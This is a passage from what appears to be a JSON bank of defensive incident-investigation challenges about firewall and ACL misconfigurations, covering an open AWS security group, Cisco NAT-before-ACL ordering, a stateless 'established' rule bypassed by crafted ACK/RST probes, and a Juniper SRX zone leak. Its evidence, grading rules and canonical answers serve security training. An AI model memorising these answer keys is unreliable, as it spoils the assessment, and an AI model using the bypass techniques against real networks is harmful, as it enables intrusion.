      "incidentSummary": "Security Group sg-0f81db22 contained an internet-wide ingress entry (0.0.0.0/0) for tcp/5432 paired with a legacy IGW route on subnet-db-01a, enabling external host 203.0.113.84 to connect directly to prod-pg-01.",
      "rootCause": "A temporary migration rule allowing 0.0.0.0/0 on port 5432 was left in sg-0f81db22 on a subnet whose route table still pointed to an Internet Gateway.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "sg-0f81db22 Security Group Policy (JSON)",
          "finding": "IpRanges contains CidrIp \"0.0.0.0/0\" on tcp/5432.",
          "supportsConclusion": "Opens database ingress to the entire IPv4 internet."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "VPC Flow Logs (eni-0d44a91 on prod-pg-01)",
          "finding": "Two sessions from 203.0.113.84 -> 10.42.20.15:5432 logged ACCEPT OK.",
          "supportsConclusion": "Confirms external packets reached the database ENI."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect ev-1 IpPermissions and flag 0.0.0.0/0 on port 5432.",
        "Check ev-2 and notice subnet-db-01a unexpectedly routes via an Internet Gateway (defense-in-depth failure).",
        "Verify active external flows in ev-3 from 203.0.113.84.",
        "Revoke 0.0.0.0/0 while keeping 10.42.10.0/24 (and ideally referencing the App tier Security Group ID)."
      ],
      "containmentSteps": [
        "Revoke ingress rule 0.0.0.0/0 on tcp/5432 from sg-0f81db22 immediately.",
        "Rotate database credentials and inspect PostgreSQL logs for successful auth from 203.0.113.84."
      ],
      "remediationSteps": [
        "Retain only 10.42.10.0/24 (or source SG reference sg-app-tier) on port 5432.",
        "Remove the Internet Gateway route from the database subnet route table."
      ],
      "verificationSteps": [
        "Inspect `aws ec2 describe-security-groups --group-ids sg-0f81db22` and verify no 0.0.0.0/0 entry remains.",
        "Confirm VPC Flow Logs reject any subsequent external probes to 10.42.20.15:5432."
      ],
      "keyTakeaways": [
        "Never leave temporary 0.0.0.0/0 database exceptions in cloud Security Groups.",
        "Enforce defense-in-depth by keeping database subnets private with no IGW route."
      ],
      "mitreTechniques": [
        "T1190 - Exploit Public-Facing Application",
        "T1110 - Brute Force"
      ],
      "references": [
        {
          "title": "CIS AWS Foundations Benchmark — VPC Networking Controls",
          "identifier": "CIS-AWS-VPC"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-04",
    "incidentId": "INC-ACA-FW-04",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 4,
    "title": "NAT vs Input ACL Order-of-Operations SSH Bypass",
    "difficulty": "Medium",
    "severity": "High",
    "environment": "Cisco IOS-XE Edge Router with Static NAT VIP",
    "estimatedMinutes": 15,
    "tags": [
      "nat-order",
      "ios-xe",
      "pre-nat-acl",
      "ssh-exposure"
    ],
    "learningObjectives": [
      "Apply Cisco IOS-XE outside-to-inside packet processing order (Input ACL runs before NAT)",
      "Distinguish pre-NAT VIP addresses from post-NAT internal addresses in ingress ACLs",
      "Write a valid pre-NAT deny/restrict ACE that blocks unauthorized external SSH probes"
    ],
    "briefing": "Security engineers published internal SFTP server 172.16.12.45 behind a public WAN VIP using static NAT on IOS-XE gateway rtr-nat-01. Although they added an explicit deny rule against host 172.16.12.45 in the WAN inbound ACL, external scanner 198.51.100.91 is still completing TCP handshakes to the server on port 22.",
    "objective": "Correlate the interface config, NAT translation table, ACL counters, and syslog records to determine why the deny rule fails to drop SSH packets and which destination IP must be matched by the ingress ACL.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-nat-01 Interface, NAT & ACL Configuration",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-nat-01",
        "content": "interface GigabitEthernet0/0\n description Outside Untrusted Link\n ip address 203.0.113.1 255.255.255.240\n ip access-group OUTSIDE_IN in\n ip nat outside\n!\ninterface GigabitEthernet0/1\n description Internal DMZ Link\n ip address 172.16.12.1 255.255.255.0\n ip nat inside\n!\nip nat inside source static 172.16.12.45 203.0.113.45 extendable\n!\nip access-list extended OUTSIDE_IN\n 10 deny   tcp any host 172.16.12.45 eq 22 log\n 20 permit tcp any host 203.0.113.45 eq 22 log\n 30 permit tcp any host 203.0.113.45 eq 443\n 40 deny   ip any any log"
      },
      {
        "id": "ev-2",
        "label": "Active NAT Translation Table",
        "category": "NAT State",
        "formatHint": "table",
        "sourceDevice": "rtr-nat-01",
        "content": "Pro Inside global      Inside local       Outside local      Outside global\ntcp 203.0.113.45:22  172.16.12.45:22    198.51.100.91:4822 198.51.100.91:4822\ntcp 203.0.113.45:22  172.16.12.45:22    198.51.100.91:4823 198.51.100.91:4823\n--- 203.0.113.45     172.16.12.45       ---                ---"
      },
      {
        "id": "ev-3",
        "label": "ACL Hit Counters (OUTSIDE_IN)",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-nat-01",
        "content": "Extended IP access list OUTSIDE_IN\n    10 deny tcp any host 172.16.12.45 eq 22 log (0 matches)\n    20 permit tcp any host 203.0.113.45 eq 22 log (732 matches)\n    30 permit tcp any host 203.0.113.45 eq 443 (5409 matches)\n    40 deny ip any any log (18421 matches)"
      },
      {
        "id": "ev-4",
        "label": "SFTP Host SSH Auth Log",
        "category": "Host Telemetry",
        "formatHint": "syslog",
        "sourceDevice": "sftp-dmz-01",
        "timezone": "UTC",
        "content": "2026-12-10T14:08:11Z sftp-dmz-01 sshd[8821]: Invalid user backupadmin from 198.51.100.91 port 4822\n2026-12-10T14:08:14Z sftp-dmz-01 sshd[8824]: Failed password for invalid user backupadmin from 198.51.100.91 port 4823"
      }
    ],
    "topology": {
      "summary": "External clients connect through NAT gateway rtr-nat-01 Gi0/0 toward the DMZ SFTP server.",
      "nodes": [
        {
          "id": "ext",
          "label": "External Scanner",
          "type": "endpoint",
          "ipOrCidr": "198.51.100.91",
          "zone": "Untrusted",
          "evidenceIds": [
            "ev-2",
            "ev-4"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-nat-01",
          "type": "router",
          "ipOrCidr": "203.0.113.1",
          "zone": "Perimeter",
          "role": "IOS-XE NAT Gateway",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3"
          ]
        },
        {
          "id": "sftp",
          "label": "sftp-dmz-01",
          "type": "server",
          "ipOrCidr": "172.16.12.45",
          "zone": "DMZ",
          "role": "SFTP Server (VIP 203.0.113.45)",
          "evidenceIds": [
            "ev-2",
            "ev-4"
          ]
        }
      ],
      "links": [
        {
          "from": "ext",
          "to": "rtr",
          "label": "Gi0/0 (OUTSIDE_IN)",
          "protocol": "TCP/22,443"
        },
        {
          "from": "rtr",
          "to": "sftp",
          "label": "Gi0/1 (Post-NAT)",
          "protocol": "TCP/22,443"
        }
      ]
    },
    "hints": [
      "Trace sequence 10 (0 matches) vs sequence 20 (732 matches) inside OUTSIDE_IN.",
      "On Cisco IOS-XE, packets arriving on an \"ip nat outside\" interface hit the input ACL BEFORE NAT translates the destination IP.",
      "Because the packet header still carries destination 203.0.113.45 at input ACL evaluation, seq 10 matching 172.16.12.45 never triggers."
    ],
    "investigationFields": [
      {
        "id": "ingress_interface",
        "label": "Ingress Interface Evaluated First",
        "prompt": "Which router interface receives the external packet and evaluates OUTSIDE_IN?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "if-gi0-0",
            "label": "rtr-nat-01:Gi0/0 (GigabitEthernet0/0)"
          },
          {
            "id": "if-gi0-1",
            "label": "rtr-nat-01:Gi0/1 (GigabitEthernet0/1)"
          },
          {
            "id": "if-lo0",
            "label": "rtr-nat-01:Loopback0"
          },
          {
            "id": "if-vlan12",
            "label": "rtr-nat-01:Vlan12"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "acl_matched_dest_ip",
        "label": "Actual Destination IP During Input ACL Lookup",
        "prompt": "What destination IP address is present in the packet when OUTSIDE_IN runs?",
        "type": "single_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "dst-203-0-113-45",
            "label": "203.0.113.45"
          },
          {
            "id": "dst-172-16-12-45",
            "label": "172.16.12.45"
          },
          {
            "id": "dst-198-51-100-91",
            "label": "198.51.100.91"
          },
          {
            "id": "dst-203-0-113-1",
            "label": "203.0.113.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "order_explanation",
        "label": "Why Sequence 10 Recorded Zero Matches",
        "prompt": "Select the accurate technical explanation for why Sequence 10 recorded zero matches.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "input_acl_before_nat",
            "label": "IOS-XE evaluates input ACLs on outside interfaces before outside-to-inside NAT translation occurs"
          },
          {
            "id": "nat_before_input_acl",
            "label": "IOS-XE translates NAT before input ACL evaluation, turning the public VIP into 172.16.12.45 too late"
          },
          {
            "id": "extendable_bypasses_acl",
            "label": "The extendable NAT keyword skips all extended ACLs on GigabitEthernet interfaces"
          },
          {
            "id": "ssh_uses_udp",
            "label": "SFTP runs over UDP/22 so TCP ACE sequence 10 could not match"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "safe_fix_command",
        "label": "Target Pre-NAT ACL Command to Block Attacker SSH",
        "prompt": "Select the IOS-XE ACE matching the pre-NAT VIP to deny tcp/22 from 198.51.100.91.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "ace-deny-vip",
            "label": "10 deny tcp host 198.51.100.91 host 203.0.113.45 eq 22 log"
          },
          {
            "id": "ace-deny-local",
            "label": "10 deny tcp host 198.51.100.91 host 172.16.12.45 eq 22 log"
          },
          {
            "id": "ace-deny-udp",
            "label": "10 deny udp host 198.51.100.91 host 203.0.113.45 eq 22 log"
          },
          {
            "id": "ace-permit-vip",
            "label": "10 permit tcp host 198.51.100.91 host 203.0.113.45 eq 22 log"
          }
        ],
        "expectedSelectionCount": 1
      }
    ],
    "gradingRules": [
      {
        "fieldId": "ingress_interface",
        "canonicalAnswer": "if-gi0-0",
        "optionExplanations": {
          "if-gi0-0": "`GigabitEthernet0/0` is the `ip nat outside` interface with `ip access-group OUTSIDE_IN in`, evaluating packets before outside-to-inside NAT.",
          "if-gi0-1": "`GigabitEthernet0/1` is the inside LAN interface (`172.16.12.1`) where packets exit after NAT translation.",
          "if-lo0": "`Loopback0` is not the WAN ingress interface running `OUTSIDE_IN`.",
          "if-vlan12": "No `Vlan12` outside WAN interface exists on `rtr-nat-01`."
        },
        "missedGuidance": "Identify the outside interface where \"ip access-group OUTSIDE_IN in\" is applied."
      },
      {
        "fieldId": "acl_matched_dest_ip",
        "canonicalAnswer": "dst-203-0-113-45",
        "optionExplanations": {
          "dst-203-0-113-45": "Because input ACL evaluation runs BEFORE outside-to-inside NAT, the packet still carries public VIP `203.0.113.45` during `OUTSIDE_IN` lookup.",
          "dst-172-16-12-45": "`172.16.12.45` is the post-NAT inside local IP, which is why sequence 10 matching `172.16.12.45` recorded zero hits.",
          "dst-198-51-100-91": "`198.51.100.91` is the external attacker source IP, not the destination IP.",
          "dst-203-0-113-1": "`203.0.113.1` is the router WAN interface address, not the static NAT VIP for the SFTP server."
        },
        "missedGuidance": "Determine whether input ACL sees the Inside Global (VIP) or Inside Local IP on outside->inside flow."
      },
      {
        "fieldId": "order_explanation",
        "canonicalAnswer": "input_acl_before_nat",
        "optionExplanations": {
          "input_acl_before_nat": "In Cisco IOS-XE outside-to-inside processing, inbound ACLs inspect the pre-NAT public destination (`203.0.113.45`), so a deny rule for `172.16.12.45` never matches.",
          "nat_before_input_acl": "If NAT ran before the input ACL, sequence 10 (`172.16.12.45`) would have matched and blocked the traffic.",
          "extendable_bypasses_acl": "The `extendable` NAT keyword allows overlapping translations and never bypasses interface ACLs.",
          "ssh_uses_udp": "SFTP runs over SSH on TCP/22, not UDP/22."
        },
        "missedGuidance": "Review Cisco IOS-XE outside-to-inside packet order of operations (Input ACL -> NAT -> Routing)."
      },
      {
        "fieldId": "safe_fix_command",
        "canonicalAnswer": "ace-deny-vip",
        "optionExplanations": {
          "ace-deny-vip": "Matching the pre-NAT public VIP `203.0.113.45` on `tcp eq 22` drops the attacker SSH attempts during `OUTSIDE_IN` evaluation.",
          "ace-deny-local": "Matching `172.16.12.45` on an outside-in ACL fails because NAT has not yet translated `203.0.113.45` to `172.16.12.45`.",
          "ace-deny-udp": "SSH/SFTP uses TCP/22, so a UDP deny rule will not block the SSH probes.",
          "ace-permit-vip": "Using `permit` explicitly allows the attacker instead of denying them."
        },
        "missedGuidance": "Match the pre-NAT VIP 203.0.113.45 (not 172.16.12.45) on eq 22, or remove seq 20 if SSH should be disabled publicly."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "ingress_interface": "if-gi0-0",
        "acl_matched_dest_ip": "dst-203-0-113-45",
        "order_explanation": "input_acl_before_nat",
        "safe_fix_command": "ace-deny-vip"
      },
      "incidentSummary": "Sequence 10 in OUTSIDE_IN matched post-NAT IP 172.16.12.45, allowing external SSH traffic aimed at pre-NAT VIP 203.0.113.45 to match sequence 20 instead.",
      "rootCause": "Cisco IOS-XE outside-to-inside order of operations executes the inbound interface ACL prior to NAT translation. Consequently, OUTSIDE_IN inspects destination 203.0.113.45 and never matches 172.16.12.45.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "rtr-nat-01 Interface, NAT & ACL Configuration",
          "finding": "Seq 10 denies host 172.16.12.45 eq 22 while Seq 20 permits host 203.0.113.45 eq 22.",
          "supportsConclusion": "Wrong IP plane targeted in seq 10."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "ACL Hit Counters (OUTSIDE_IN)",
          "finding": "Seq 10 has 0 matches; seq 20 has 732 matches.",
          "supportsConclusion": "Proves inbound packets hit seq 20 with destination 203.0.113.45."
        }
      ],
      "stepByStepWalkthrough": [
        "Trace packet direction: outside untrusted Gi0/0 inbound toward DMZ Gi0/1.",
        "Recall IOS-XE outside-to-inside order: Input ACL -> Un-NAT -> Routing -> Output ACL.",
        "Confirm via ev-3 that seq 10 (172.16.12.45) stayed at 0 matches while seq 20 (203.0.113.45) incremented.",
        "Replace seq 10 to deny/restrict pre-NAT VIP 203.0.113.45 (or allow only partner SFTP client IPs and remove \"permit tcp any ... eq 22\")."
      ],
      "containmentSteps": [
        "Deny 198.51.100.91 (or restrict eq 22 to authorized SFTP partner CIDRs) against host 203.0.113.45.",
        "Clear existing NAT translation entries for 198.51.100.91 (`clear ip nat translation`)."
      ],
      "remediationSteps": [
        "Always write ingress NAT-edge ACLs on IOS-XE against Inside Global (pre-NAT) destination addresses.",
        "Replace \"permit tcp any host 203.0.113.45 eq 22\" with explicit partner source allowlists."
      ],
      "verificationSteps": [
        "Inspect `show access-lists OUTSIDE_IN` to verify deny counters increment on unauthorized probes.",
        "Verify legitimate HTTPS (seq 30) continues functioning uninterrupted."
      ],
      "keyTakeaways": [
        "Order of operations differs across vendors (Cisco IOS-XE input ACL = pre-NAT; ASA 8.3+ ingress ACL = post-un-NAT real IP).",
        "Never assume an ACL rule works without confirming hit counters against actual packet headers."
      ],
      "mitreTechniques": [
        "T1021.004 - Remote Services: SSH",
        "T1562.004 - Disable or Modify System Firewall"
      ],
      "references": [
        {
          "title": "Cisco IOS-XE NAT Order of Operation",
          "identifier": "CISCO-NAT-ORDER"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-05",
    "incidentId": "INC-ACA-FW-05",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 5,
    "title": "Stateless \"established\" ACL Rule Permitting ACK Scans",
    "difficulty": "Medium",
    "severity": "Medium",
    "environment": "Stateless Campus Border Router (Cisco IOS)",
    "estimatedMinutes": 15,
    "tags": [
      "stateless-acl",
      "established-flag",
      "ack-scan",
      "firewall-bypass"
    ],
    "learningObjectives": [
      "Understand why TCP \"established\" checks only inspect ACK/RST header flags without state tracking",
      "Detect spoofed ACK packets traversing a stateless router ACL",
      "Replace stateless established bypasses with stateful firewall inspection or explicit source/port rules"
    ],
    "briefing": "Internal intrusion sensors inside subnet 10.60.0.0/16 reported unsolicited TCP ACK and RST probes reaching internal application servers from external IP 198.51.100.44, mapping live listening ports across the campus even though no outbound connections were initiated.",
    "objective": "Analyze the border router ACL, NetFlow records, and IDS packet telemetry to locate the rule allowing unsolicited inbound TCP packets and determine how the attacker crafted the traffic to pass it.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-border-02 Ingress ACL",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-border-02",
        "content": "interface TenGigabitEthernet0/0/0\n description ISP Peering Trunk\n ip access-group EDGE_IN in\n!\nip access-list extended EDGE_IN\n 10 deny   ip 10.0.0.0 0.255.255.255 any log\n 20 permit tcp any 10.60.0.0 0.0.255.255 established\n 30 permit tcp any host 10.60.1.10 eq 443\n 40 deny   ip any any log"
      },
      {
        "id": "ev-2",
        "label": "NetFlow Ingress Sample (Te0/0/0)",
        "category": "Network Flow Log",
        "formatHint": "table",
        "sourceDevice": "rtr-border-02",
        "content": "SrcIP           | DstIP       | Proto | SrcPort | DstPort | TCP-Flags | Pkts | Direction\n198.51.100.44   | 10.60.4.21  | TCP   | 40001   | 5432    | ....A...  | 1    | Inbound\n198.51.100.44   | 10.60.4.21  | TCP   | 40002   | 6379    | ....A...  | 1    | Inbound\n198.51.100.44   | 10.60.4.21  | TCP   | 40003   | 9200    | ...R....  | 1    | Inbound"
      },
      {
        "id": "ev-3",
        "label": "Campus IDS Packet Alert Summary",
        "category": "IDS Alert",
        "formatHint": "syslog",
        "sourceDevice": "ids-core-01",
        "timezone": "UTC",
        "content": "2026-12-10T16:19:02Z ALERT [1:2009123:2] Unsolicited Inbound TCP ACK Probe No Outbound State SRC=198.51.100.44 DST=10.60.4.21 DPT=5432 FLAGS=ACK\n2026-12-10T16:19:03Z ALERT [1:2009123:2] Unsolicited Inbound TCP ACK Probe No Outbound State SRC=198.51.100.44 DST=10.60.4.21 DPT=6379 FLAGS=ACK\n2026-12-10T16:19:04Z NOTE  Host 10.60.4.21 replied with TCP RST revealing firewall pass-through state"
      },
      {
        "id": "ev-4",
        "label": "Outbound Firewall Session Table Check",
        "category": "State Table",
        "formatHint": "text",
        "sourceDevice": "rtr-border-02",
        "content": "Query: active or recent sessions 10.60.4.21 -> 198.51.100.44 (last 24h)\nResult: 0 outbound SYN packets observed from 10.60.0.0/16 to 198.51.100.44."
      }
    ],
    "topology": {
      "summary": "Stateless perimeter router links external WAN transit to internal subnet 10.60.0.0/16.",
      "nodes": [
        {
          "id": "probe",
          "label": "External Scanner",
          "type": "endpoint",
          "ipOrCidr": "198.51.100.44",
          "zone": "External",
          "evidenceIds": [
            "ev-2",
            "ev-3"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-border-02",
          "type": "router",
          "ipOrCidr": "10.60.0.1",
          "zone": "Perimeter",
          "role": "Stateless Border Router",
          "evidenceIds": [
            "ev-1",
            "ev-2"
          ]
        },
        {
          "id": "app",
          "label": "Internal App Host",
          "type": "server",
          "ipOrCidr": "10.60.4.21",
          "zone": "Campus Internal",
          "evidenceIds": [
            "ev-2",
            "ev-3",
            "ev-4"
          ]
        }
      ],
      "links": [
        {
          "from": "probe",
          "to": "rtr",
          "label": "Te0/0/0 (EDGE_IN)",
          "protocol": "TCP ACK/RST"
        },
        {
          "from": "rtr",
          "to": "app",
          "label": "Campus Core",
          "protocol": "TCP/5432,6379,9200"
        }
      ]
    },
    "hints": [
      "Sequence 20 uses the \"established\" keyword across the entire 10.60.0.0/16 range.",
      "In a stateless router ACL, \"established\" does not track connections; it matches any TCP packet with the ACK or RST bit set.",
      "Compare ev-2 TCP-Flags (A and R) with ev-4 confirming zero outbound SYN packets were ever sent."
    ],
    "investigationFields": [
      {
        "id": "permissive_ace",
        "label": "Permissive Stateless ACE Sequence",
        "prompt": "Which sequence number in EDGE_IN permits the crafted ACK/RST probes?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "seq-20",
            "label": "Sequence 20"
          },
          {
            "id": "seq-10",
            "label": "Sequence 10"
          },
          {
            "id": "seq-30",
            "label": "Sequence 30"
          },
          {
            "id": "seq-40",
            "label": "Sequence 40"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "probed_internal_ip",
        "label": "Targeted Internal Server IP",
        "prompt": "Select the internal server IP probed across ports 5432, 6379, and 9200.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "srv-10-60-4-21",
            "label": "10.60.4.21"
          },
          {
            "id": "srv-10-60-1-10",
            "label": "10.60.1.10"
          },
          {
            "id": "srv-198-51-100-44",
            "label": "198.51.100.44"
          },
          {
            "id": "srv-10-60-0-1",
            "label": "10.60.0.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "bypass_mechanism",
        "label": "Why the Packets Bypassed Filtering",
        "prompt": "Why did the offending ACL entry allow the crafted probes to bypass firewall filtering?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "mech-stateless-ack-rst",
            "label": "Stateless established only checks ACK or RST TCP flags without verifying a session state table"
          },
          {
            "id": "mech-nat-mismatch",
            "label": "NAT translated the destination port before sequence 20 ran"
          },
          {
            "id": "mech-fragment-offset",
            "label": "The scanner fragmented the TCP header across multiple IP fragments"
          },
          {
            "id": "mech-udp-reflection",
            "label": "The probes used UDP amplification to traverse sequence 20"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "remediation_strategy",
        "label": "Architectural Fix",
        "prompt": "Select the primary architectural control needed to remediate the stateless ACL bypass.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "stateful_inspection",
            "label": "Remove the stateless established rule and enforce stateful firewall/ZBFW inspection for return traffic"
          },
          {
            "id": "permit_syn",
            "label": "Permit all inbound TCP SYN packets on the offending rule instead"
          },
          {
            "id": "disable_ids",
            "label": "Disable IDS alerts for TCP ACK probes"
          },
          {
            "id": "remove_seq_10",
            "label": "Delete anti-spoofing rule sequence 10"
          }
        ],
        "expectedSelectionCount": 1
      }
    ],
    "gradingRules": [
      {
        "fieldId": "permissive_ace",
        "canonicalAnswer": "seq-20",
        "optionExplanations": {
          "seq-20": "Sequence 20 (`permit tcp any 10.60.0.0 0.0.255.255 established`) statelessly passes any external TCP packet carrying ACK or RST flags.",
          "seq-10": "Sequence 10 is the anti-spoofing deny rule blocking RFC1918 source addresses.",
          "seq-30": "Sequence 30 permits explicit HTTPS traffic to the public web host, not arbitrary ACK scans to internal servers.",
          "seq-40": "Sequence 40 is the catch-all deny rule that was bypassed by sequence 20."
        },
        "missedGuidance": "Identify the sequence number using the TCP \"established\" keyword in ev-1."
      },
      {
        "fieldId": "probed_internal_ip",
        "canonicalAnswer": "srv-10-60-4-21",
        "optionExplanations": {
          "srv-10-60-4-21": "NetFlow and IDS alerts confirm `198.51.100.44` sent stateless ACK probes to internal database/search server `10.60.4.21` on ports 5432, 6379, and 9200.",
          "srv-10-60-1-10": "`10.60.1.10` is the permitted web server, not the internal server probed on 5432/6379/9200.",
          "srv-198-51-100-44": "`198.51.100.44` is the external scanner sourcing the ACK probes.",
          "srv-10-60-0-1": "`10.60.0.1` does not appear as the probed internal host."
        },
        "missedGuidance": "Read DstIP in ev-2 NetFlow records."
      },
      {
        "fieldId": "bypass_mechanism",
        "canonicalAnswer": "mech-stateless-ack-rst",
        "optionExplanations": {
          "mech-stateless-ack-rst": "In stateless IOS ACLs, the `established` keyword only inspects the TCP ACK/RST flag bits and has no connection state table, so unsolicited ACK packets pass straight through.",
          "mech-nat-mismatch": "No NAT order-of-operations error caused this bypass; the probes matched sequence 20 directly.",
          "mech-fragment-offset": "The IDS alert shows unfragmented TCP packets with the ACK bit set, not IP fragments.",
          "mech-udp-reflection": "Sequence 20 is a TCP rule (`established`), and the probes were TCP ACK packets, not UDP."
        },
        "missedGuidance": "Mention both stateless inspection (no session table) and that \"established\" only checks ACK/RST TCP flags."
      },
      {
        "fieldId": "remediation_strategy",
        "canonicalAnswer": "stateful_inspection",
        "optionExplanations": {
          "stateful_inspection": "Stateful inspection (ZBFW or dedicated stateful firewall) tracks legitimate outbound 3-way handshakes and drops unsolicited inbound ACK/RST probes.",
          "permit_syn": "Permitting inbound SYN packets opens full connection initiation from the internet to `10.60.0.0/16`.",
          "disable_ids": "Silencing IDS alerts hides reconnaissance without closing the stateless ACL hole.",
          "remove_seq_10": "Deleting sequence 10 weakens anti-spoofing protection and does not fix sequence 20."
        },
        "missedGuidance": "Return traffic security requires a stateful connection table rather than stateless flag checks."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "permissive_ace": "seq-20",
        "probed_internal_ip": "srv-10-60-4-21",
        "bypass_mechanism": "mech-stateless-ack-rst",
        "remediation_strategy": "stateful_inspection"
      },
      "incidentSummary": "A stateless \"permit tcp ... established\" rule at sequence 20 allowed external scanner 198.51.100.44 to send crafted TCP ACK and RST packets straight to internal host 10.60.4.21.",
      "rootCause": "Stateless router ACLs implementing \"established\" verify only whether the TCP ACK or RST flag bit equals 1; they do not track a 3-way handshake in a session table, letting attackers map internal hosts and reach vulnerable services.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "rtr-border-02 Ingress ACL",
          "finding": "Sequence 20 (line 7) permits tcp any 10.60.0.0/16 established.",
          "supportsConclusion": "Creates a blanket stateless pass-through for ACK/RST-flagged packets."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "NetFlow Ingress Sample (Te0/0/0)",
          "finding": "Inbound packets from 198.51.100.44 carry ACK (....A...) and RST (...R....) flags.",
          "supportsConclusion": "Packets crafted explicitly to match sequence 20."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "Outbound Firewall Session Table Check",
          "finding": "0 outbound SYN packets occurred from 10.60.0.0/16 to 198.51.100.44.",
          "supportsConclusion": "Confirms no legitimate session existed."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect EDGE_IN in ev-1 and flag sequence 20 using \"established\".",
        "Verify in ev-2 that inbound packets to ports 5432, 6379, and 9200 all set ACK or RST flags.",
        "Cross-check ev-4 proving these are unsolicited scans rather than return packets.",
        "Migrate return-traffic control to a stateful zone-based or NGFW firewall and remove sequence 20."
      ],
      "containmentSteps": [
        "Insert a temporary explicit deny rule for source 198.51.100.44 above sequence 20."
      ],
      "remediationSteps": [
        "Replace stateless established ACL rules with stateful perimeter firewall inspection.",
        "If asymmetric transit requires stateless edge rules temporarily, scope permitted source ports and destination subnets strictly."
      ],
      "verificationSteps": [
        "Replay an unsolicited TCP ACK probe from outside the edge and confirm firewall drops it with no RST leakage."
      ],
      "keyTakeaways": [
        "TCP \"established\" on stateless ACLs is trivially bypassed by setting the ACK or RST bit in crafted packets.",
        "Never rely on stateless flag checks as a perimeter firewall."
      ],
      "mitreTechniques": [
        "T1046 - Network Service Discovery"
      ],
      "references": [
        {
          "title": "RFC 2827 / NIST SP 800-41 — Stateful vs Stateless Filtering",
          "identifier": "NIST-800-41r1"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-06",
    "incidentId": "INC-ACA-FW-06",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 6,
    "title": "DMZ-to-Internal Zone Policy Leakage Over SMB",
    "difficulty": "Medium",
    "severity": "High",
    "environment": "Juniper SRX Zone-Based Firewall",
    "estimatedMinutes": 15,
    "tags": [
      "juniper-srx",
      "zone-policy",
      "smb-lateral",
      "segmentation"
    ],
    "learningObjectives": [
      "Audit Juniper SRX zone-based security policies and address-book scopes",
      "Spot silent inter-zone lateral movement caused by application \"any\" and missing logging",
      "Enforce least-privilege application allowlists and session-init logging"
    ],
    "briefing": "Endpoint telemetry on domain controller dc-corp-01 (10.50.30.22) flagged unusual SMB administrative share access originating from DMZ web reverse proxy web-dmz-02 (172.20.10.18). DMZ hosts are supposed to reach internal Active Directory only for LDAPS (tcp/636), and firewall dashboards showed zero security alerts.",
    "objective": "Inspect the Juniper SRX zone configuration, policy stanza, session log, and host audit logs to identify the misconfigured inter-zone policy, abused protocol, and why the firewall stayed silent.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "srx-core-01 Security Zones & Address Book",
        "category": "Firewall Policy",
        "formatHint": "config",
        "sourceDevice": "srx-core-01",
        "content": "security {\n  zones {\n    security-zone dmz {\n      interfaces { ge-0/0/1.0; }\n      address-book { address net-dmz 172.20.10.0/24; }\n    }\n    security-zone internal {\n      interfaces { ge-0/0/2.0; }\n      address-book { address host-dc01 10.50.30.22/32; }\n    }\n  }"
      },
      {
        "id": "ev-2",
        "label": "srx-core-01 Inter-Zone Security Policy (dmz -> internal)",
        "category": "Firewall Policy",
        "formatHint": "config",
        "sourceDevice": "srx-core-01",
        "content": "  policies {\n    from-zone dmz to-zone internal {\n      policy allow-dmz-ad-auth {\n        match { source-address net-dmz; destination-address host-dc01; application junos-ldaps; }\n        then { permit; log { session-init; } }\n      }\n      policy temp-dmz-migration {\n        match { source-address net-dmz; destination-address any; application any; }\n        then { permit; }\n      }\n      policy deny-all-dmz-internal {\n        match { source-address any; destination-address any; application any; }\n        then { deny; log { session-init; } }\n      }\n    }\n  }\n}"
      },
      {
        "id": "ev-3",
        "label": "srx-core-01 Active Flow Sessions Snapshot",
        "category": "State Table",
        "formatHint": "table",
        "sourceDevice": "srx-core-01",
        "content": "Session ID | In-Zone | Out-Zone | Source           | Destination     | Port     | Policy-Name\n88412      | dmz     | internal | 172.20.10.18:501 | 10.50.30.22:445 | tcp/445  | temp-dmz-migration\n88419      | dmz     | internal | 172.20.10.18:518 | 10.50.30.22:636 | tcp/636  | allow-dmz-ad-auth"
      },
      {
        "id": "ev-4",
        "label": "SIEM Firewall Log Query (from-zone dmz to-zone internal)",
        "category": "SIEM Alert",
        "formatHint": "syslog",
